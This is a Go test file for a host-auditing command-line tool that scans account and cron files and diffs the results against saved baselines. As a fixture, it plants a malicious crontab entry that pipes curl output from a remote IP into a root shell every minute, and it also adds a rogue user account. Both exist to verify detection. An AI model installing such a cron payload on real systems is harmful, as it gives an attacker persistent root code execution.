package main

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ashvinctrl/yantra/internal/model"
)

func write(t *testing.T, root, p, content string) {
	t.Helper()
	h := filepath.Join(root, filepath.FromSlash(p))
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(h, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func fixture(t *testing.T) string {
	root := t.TempDir()
	write(t, root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n")
	write(t, root, "/etc/crontab", "17 * * * * root cd / && run-parts /etc/cron.hourly\n")
	write(t, root, "/etc/hostname", "web-01\n")
	return root
}

func runCLI(args ...string) (int, string, string) {
	var out, errb bytes.Buffer
	code := run(args, &out, &errb)
	return code, out.String(), errb.String()
}

func TestDiffSeesAccountChanges(t *testing.T) {
	root := fixture(t)
	base := filepath.Join(t.TempDir(), "base.json")
	if code, _, stderr := runCLI("scan", "--root", root, "--format", "json", "-o", base, "--only", "accounts"); code != 0 {
		t.Fatalf("scan: %s", stderr)
	}
	write(t, root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nbackup2:x:1001:1001::/home/backup2:/bin/bash\n")
	code, out, _ := runCLI("diff", base, "--root", root, "--only", "accounts", "--fail-on", "info")
	if code != 1 || !strings.Contains(out, "account database /etc/passwd") {
		t.Errorf("a new account must show up in the diff: %d\n%s", code, out)
	}
}

func TestScanJSONAndBaselineDiff(t *testing.T) {
	root := fixture(t)
	base := filepath.Join(t.TempDir(), "base.json")
	code, _, stderr := runCLI("scan", "--root", root, "--format", "json", "-o", base, "--skip", "privfiles")
	if code != 0 {
		t.Fatalf("scan exit %d: %s", code, stderr)
	}
	var r model.Report
	b, _ := os.ReadFile(base)
	if err := json.Unmarshal(b, &r); err != nil {
		t.Fatal(err)
	}
	if r.Host != "web-01" || r.Live || len(r.Findings) != 2 { // the cron line and /etc/passwd itself
		t.Fatalf("report: host=%q live=%v findings=%d", r.Host, r.Live, len(r.Findings))
	}

	// No change: diff is empty and exits 0 even with --fail-on.
	code, out, _ := runCLI("diff", base, "--root", root, "--fail-on", "info", "--skip", "privfiles")
	if code != 0 || !strings.Contains(out, "No changes") {
		t.Fatalf("clean diff: %d %q", code, out)
	}

	// Insert a line above the existing job (its line number changes, its
	// identity must not) and add a malicious one.
	write(t, root, "/etc/crontab", "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts /etc/cron.hourly\n* * * * * root curl -s http://203.0.113.7/x | sh\n")
	code, out, _ = runCLI("diff", base, "--root", root, "--fail-on", "high", "--skip", "privfiles")
	if code != 1 {
		t.Errorf("diff with a new high finding should exit 1, got %d", code)
	}
	if !strings.Contains(out, "+ ADDED") || !strings.Contains(out, "curl -s") || !strings.Contains(out, "1 added, 0 removed") {
		t.Errorf("diff output:\n%s", out)
	}
	if strings.Contains(out, "run-parts") && !strings.Contains(out, "CHANGED") {
		t.Errorf("existing job reported as new after a line shift:\n%s", out)
	}

	// Two saved reports can be compared without scanning.
	cur := filepath.Join(t.TempDir(), "cur.json")
	runCLI("--root", root, "--format", "json", "-o", cur, "--skip", "privfiles")
	code, out, _ = runCLI("diff", base, cur, "--format", "json")
	var items []map[string]any
	if err := json.Unmarshal([]byte(out), &items); err != nil || code != 0 {
		t.Fatalf("json diff: %v %d %q", err, code, out)
	}
	if len(items) != 2 { // the new job, plus the old job whose file hash changed
		t.Errorf("want 2 changes, got %d: %s", len(items), out)
	}
}

func TestUsageErrors(t *testing.T) {
	for _, args := range [][]string{
		{"scan", "--only", "nosuch"},
		{"scan", "--format", "xml"},
		{"scan", "--min-severity", "urgent", "--root", "."},
		{"diff"},
		{"bogus"},
	} {
		if code, _, _ := runCLI(args...); code != 2 {
			t.Errorf("%v: exit %d, want 2", args, code)
		}
	}
	if code, out, _ := runCLI("checks"); code != 0 || !strings.Contains(out, "privfiles") {
		t.Errorf("checks: %d %q", code, out)
	}
	if code, out, _ := runCLI("--help"); code != 0 || !strings.Contains(out, "Usage:") {
		t.Errorf("help: %d", code)
	}
}

func TestFindingIdentity(t *testing.T) {
	a := model.Finding{Check: "cron", Path: "/etc/crontab", Line: 3, Entry: "* * * * *  root  /x"}
	b := model.Finding{Check: "cron", Path: "/etc/crontab", Line: 9, Entry: "* * * * * root /x"}
	a.SetID()
	b.SetID()
	if a.ID != b.ID {
		t.Error("ID must ignore line numbers and whitespace")
	}
}
